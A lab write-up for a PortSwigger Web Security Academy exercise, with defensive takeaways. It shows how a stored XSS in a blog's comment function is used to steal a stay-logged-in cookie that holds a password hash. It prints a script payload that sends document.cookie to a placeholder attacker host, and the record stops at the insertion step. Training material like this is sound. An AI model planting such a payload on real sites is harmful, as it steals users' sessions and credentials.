# Offline password cracking

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Limited detail

## Report overview

The lab stored a password hash in a stay-logged-in cookie and exposed an XSS
vulnerability in the comment function. The record captures the comment markup
and a payload that sends `document.cookie` to a webhook. It stops after the
instruction to insert the payload; it does not record the captured cookie, the
cracked password or the account deletion.

## Defensive takeaways

- Encode comment content for its HTML context so user input cannot create a
  script element.
- Keep password hashes out of client cookies. Use opaque session identifiers and
  set `HttpOnly` on cookies that scripts do not need.

## Defensive references

- [Input validation and interpreter boundaries](../../../defense/techniques/input-boundaries.md)
- [Credential exposure prevention](../../../defense/techniques/secret-handling.md)
- [Web authorization and account recovery](../../../defense/techniques/web-access-control.md)
- [Evidence handling and artifact review](../../../defense/techniques/evidence-handling.md)

<!-- /brain:report -->

> This lab stores the user's password hash in a cookie. It also contains an XSS
> vulnerability in the comment function. To solve the lab, obtain Carlos's
> stay-logged-in cookie and use it to crack his password. Then log in as
> `carlos` and delete his account from the My account page.
>
> Your credentials: `wiener:peter`
>
> Victim's username: `carlos`

---

## Map the comment function

### Log in and inspect the rendered comments

Log in with the attacker account and read the source of a post with comments.
The rendered comment places the author and body inside HTML elements.

```html
 <img src="/resources/images/avatarDefault.svg" class="avatar">                            <a id="author" href="http://test.com">test2</a> | 09 December 2026
                        </p>
                        <p>test1</p>
```

### The comment body is inserted into a paragraph

The body appears inside a `<p>` element. A test needs to escape that context
before it can add a script element.

## Capture the cookie with an XSS payload

Use a webhook endpoint to receive the request. The recorded payload creates an
image request with the cookie in the URL.

```html
<script>
new Image().src='http://TU_IP:8080/stealc='+document.cookie;
</script>
```

### Insert the payload

Submit the payload through the comment function. The payload targets the
comment rendering path, not the login form.

## Last recorded step

The record ends after the payload insertion instruction. It does not show the
webhook request, the captured cookie value, the offline crack or the account
deletion. Treat the missing results as unverified.

## Related notes

- [Input validation and interpreter boundaries](../../../defense/techniques/input-boundaries.md)
- [Credential exposure prevention](../../../defense/techniques/secret-handling.md)
- [Web authorization and account recovery](../../../defense/techniques/web-access-control.md)
- [Evidence handling and artifact review](../../../defense/techniques/evidence-handling.md)
